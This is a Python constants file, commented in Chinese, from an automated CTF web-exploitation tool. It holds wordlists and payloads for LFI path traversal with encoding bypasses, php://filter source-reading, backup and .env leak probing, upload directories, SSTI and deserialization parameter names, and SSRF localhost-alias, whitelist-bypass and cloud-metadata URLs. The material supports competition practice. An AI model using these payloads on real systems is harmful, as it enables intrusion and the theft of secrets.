# -*- coding: utf-8 -*-
"""路径/名字字典集中地。

拆分说明: 原单文件里这些常量散落在各模块定义区之间, 且存在跨模块引用
(read 的 ARCHIVES 被 deser 引用、upload 的目录表被 rce 引用),
集中放到一处后模块间不再横向 import, 注册关系全部经由本包。
"""

from __future__ import annotations

# ── 模块一: 源码直读 ──────────────────────────────────────────────

FLAG_PATHS = [
    "/flag", "/flag.txt", "/flag.php", "/flag.html", "/theflag", "/key.txt",
    "/flag/flag", "/flag/flag.txt", "/f14g", "/fl4g.txt", "/flag_is_here",
    "/home/ctf/flag", "/app/flag", "/tmp/flag", "/var/www/html/flag",
]
LEAK_PATHS = [
    "/robots.txt", "/sitemap.xml", "/.env", "/.git/HEAD", "/.git/config",
    "/.svn/entries", "/.DS_Store", "/.idea/workspace.xml", "/web.config",
    "/composer.json", "/package.json", "/README.md", "/readme.txt",
    "/phpinfo.php", "/info.php", "/test.php", "/i.php", "/lfi.php",
    "/config.php", "/config.php.bak", "/db.php", "/conn.php", "/connect.php",
    "/php.ini", "/.bash_history", "/.mysql_history", "/server-status",
    "/backup/", "/admin/", "/console", "/debug", "/api/", "/upload/",
]
BACKUP_BASES = [
    "index.php", "index.html", "config.php", "flag.php", "login.php",
    "upload.php", "db.php", "conn.php", "web.config", "index", "www",
]
BACKUP_SUFFIXES = [
    ".bak", ".swp", ".swo", ".old", ".orig", ".save", ".copy", ".tmp",
    ".txt", ".zip", ".tar.gz", ".tar", ".rar", ".7z", ".inc", ".dist",
    ".1", ".2", ".phps", "~",
]
ARCHIVES = [
    "/www.zip", "/wwwroot.zip", "/web.zip", "/html.zip", "/site.zip",
    "/backup.zip", "/source.zip", "/src.zip", "/code.zip", "/1.zip",
    "/web.tar.gz", "/www.tar.gz", "/backup.tar.gz", "/html.tar.gz",
    "/webroot.tar.gz", "/www.rar", "/backup.rar", "/web.7z", "/release.zip",
]
LFI_WRAPPERS = [
    "{t}", "../{t}", "../../{t}", "../../../{t}", "../../../../{t}",
    "../../../../../{t}", "../../../../../../{t}", "../../../../../../../{t}",
    "../../../../../../../../{t}",
    "....//....//....//....//{t}",
    "....//....//....//....//....//....//{t}",
    "..././..././..././..././{t}",
    "..%2f..%2f..%2f..%2f{t}",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f{t}",
    "%252e%252e%252f%252e%252e%252f%252e%252e%252f{t}",
    "..%c0%af..%c0%af..%c0%af..%c0%af{t}",
    "{t}%00.jpg",
]
PHP_FILTERS = [
    "php://filter/convert.base64-encode/resource={t}",
    "php://filter/read=convert.base64-encode/resource={t}",
    # iconv 变体: convert.base64/rot13 被黑名单(base|rot)拦时的无关键字替代;
    # 输出是 UTF-7 字节流, 由 utf7_decode_blobs 在响应侧还原
    "php://filter/convert.iconv.UTF-8.UTF-7/resource={t}",
]
LFI_PARAM_NAMES = [
    "file", "filename", "filepath", "path", "page", "include", "inc",
    "template", "tpl", "lang", "doc", "document", "folder", "root", "dir",
    "view", "content", "src", "source", "read", "show", "site", "pg", "p",
    "cat", "action", "module", "url", "load", "name", "f", "mod",
    "category", "page_id", "imgfile",
]
LFI_MARKERS = [
    "root:x:0:0", "root:x:0:0:root", "PATH=/usr", "USER=", "www-data:x",
    "<?php", "<?=", "$flag", "flag{",
]
# 预过滤用的强标记(系统文件签名): 不含 "<?php"/"flag{" 这类页面自身就可能带的
# 源码/样式标记——它们只适合当"已确认可控"的命中证据, 当怀疑判据会把
# "显示源码的页面"上所有参数都判成可疑
LFI_QUICK_MARKERS = ("root:x:0:0", "www-data:x", "PATH=/usr", "daemon:x:")
# 截断绕过族的通用前缀候选(校验白名单里最常见的"本地文件名"):
# 实际使用时与爬取/源码挖到的页面文件名合并去重, 见 read.py
LFI_TRUNC_PREFIXES = [
    "index.php", "hint.php", "config.php", "login.php", "check.php",
    "source.php",
]

# ── 模块二: 文件上传 ──────────────────────────────────────────────

UPLOAD_PAGES = [
    "/", "/index.php", "/index.html", "/upload.php", "/upload.html",
    "/upfile.php", "/file.php", "/up.php", "/admin/upload.php",
    "/upload/", "/uploads/", "/fileupload.php", "/image.php", "/avatar.php",
]
UPLOAD_DIRS = [
    "upload/", "uploads/", "files/", "file/", "images/", "img/", "static/",
    "data/", "tmp/", "temp/", "up/", "attachment/", "attachments/", "pic/",
    "picture/", "user/", "avatar/", "media/", "",
]

# ── 模块六: 反序列化 ──────────────────────────────────────────────

DESER_PARAM_NAMES = [
    "select", "data", "input", "ser", "str", "param", "obj", "object",
    "unserialize", "payload", "token", "info", "content", "code", "name", "id",
]

# ── 模块七: 模板注入 ──────────────────────────────────────────────
# 反射端点盲打: 注入点常藏在首页无链接的 /error 之类页面
SSTI_PAGES = [
    "/error", "/debug", "/test", "/render", "/view", "/page",
    "/template", "/tpl", "/hello", "/greet", "/index.php",
]
SSTI_PARAMS = ["msg", "name", "content", "template", "input", "q"]

# ── 模块: SSRF ──────────────────────────────────────────────────

# url 类参数字典: 表单/页面参数名命中即入候选(与 LFI 字典有意重叠, 各模块独立打)
SSRF_PARAM_NAMES = [
    "url", "link", "site", "path", "src", "source", "img", "image", "target",
    "host", "domain", "addr", "address", "proxy", "fetch", "load", "get",
    "request", "redirect", "goto", "next", "callback", "u", "uri", "file",
    "filename", "filepath", "doc", "view", "jump", "return", "return_to",
    "returnurl", "continue", "dest", "destination", "location", "ref", "web",
    "weburl", "homepage", "pic", "avatar", "page_url", "curl", "remote",
]
# 服务端外连失败签名(裸串, 模块内聚合成正则): 出现即证"服务端真的去连了"
SSRF_FETCH_ERRORS = [
    "connection refused", "connection was refused", "failed to connect",
    "could not connect", "couldn't connect to", "curl error", "curl_exec",
    "getaddrinfo", "name or service not known", "nodename nor servname",
    "connection timed out", "connection attempt failed", "http request failed",
    "failed to open stream", "network is unreachable", "err_connection_refused",
    "empty reply from server", "max retries exceeded", "newconnectionerror",
    "connectexception", "unknown host", "no route to host", "timed out",
]
# 内网响应内容标记: 外部页不会有的服务指纹(passwd/redis/mysql/tomcat 默认页)
SSRF_INTERNAL_MARKERS = [
    "root:x:0:0", "www-data:x", "redis_version", "-ERR ", "-NOAUTH",
    "welcome to nginx", "it works!", "apache2 ubuntu default page",
    "directory listing for", "mysql", "tomcat", "jenkins", "docker",
]
# 127.0.0.1 的等价写法: 字面量被黑名单拦时的绕过族(deep 段按序降级)
SSRF_LOCAL_ALIASES = [
    "127.0.0.1", "localhost", "0.0.0.0", "127.1", "0x7f.0.0.1",
    "0177.0.0.1", "2130706433", "127.000.000.001", "[::1]", "localtest.me",
]
# @ 白名单绕过形态: 校验"URL 必须包含某域名"时的 userinfo/fragment 花活
# (服务端实际连的是 @ 后的 127.0.0.1)
SSRF_AT_BYPASS = [
    "http://www.baidu.com@127.0.0.1:9/{m}",     # userinfo: 域名在前
    "http://127.0.0.1:9/{m}#@www.baidu.com",    # fragment: 域名缀尾
]
# C 段内网候选(确认点后的内网主机矩阵; 响应/源码里挖到的内网 URL 优先)
SSRF_INTRANET_BASES = ["172.16.0.", "172.17.0.", "192.168.0.", "192.168.1.",
                       "10.0.0."]
SSRF_INTRANET_HOSTS = ["1", "2", "3", "4", "5"]
# http 通道内网端口矩阵(CTF 内网服务常见面)
SSRF_PORTS = [80, 8080, 8000, 8888, 5000, 3000, 6379, 11211, 3306, 9000]
# 云 metadata 端点(公有云靶机兜底, 一发成本)
SSRF_METADATA = [
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
]

# ── v2 agent 层: recon 轻量侦查 ──────────────────────────────────

# 精选侦查路径(~26 发): 命中率最高的泄露/备份/flag 直读面。
# 正文点名的归档名(www.tar.gz 之类)不在此表 —— recon 会单独从页面正文提取,
# 那是实战里源码泄露的主要入口(高明的黑客/我真的会谢两题的教训)。
RECON_PATHS = [
    "/robots.txt", "/flag", "/flag.txt", "/flag.php",
    "/www.zip", "/www.tar.gz", "/web.zip", "/backup.zip", "/src.zip",
    "/.git/HEAD", "/.DS_Store", "/.env",
    "/index.php.bak", "/index.php~", "/index.php.swp", "/.index.php.swp",
    "/phpinfo.php", "/phpinfo.php.bak",
    "/composer.json", "/package.json",
    "/admin/", "/login.php", "/register.php", "/upload/", "/shell.php",
    "/server-status", "/console",
]

# 静态资产后缀(视频/字体/样式/脚本): 永远不是上传落点也不是 webshell。
# 实案(CTF² 2026-10-30): 响应页 <source src="videos/bg.mp4"> 被 _guess_urls
# 收进候选, 200 达后被当 shell 点逐载荷 POST, 每次拖回几 MB 被限速的视频体,
# 把矩阵线程磨死几十分钟。
import re as _re
STATIC_ASSET_RX = _re.compile(
    r"\.(?:mp4|webm|mkv|mov|avi|mp3|wav|ogg|css|js|mjs|map|ico|svg"
    r"|woff2?|ttf|eot|otf)(?:[?#]|$)", _re.I)
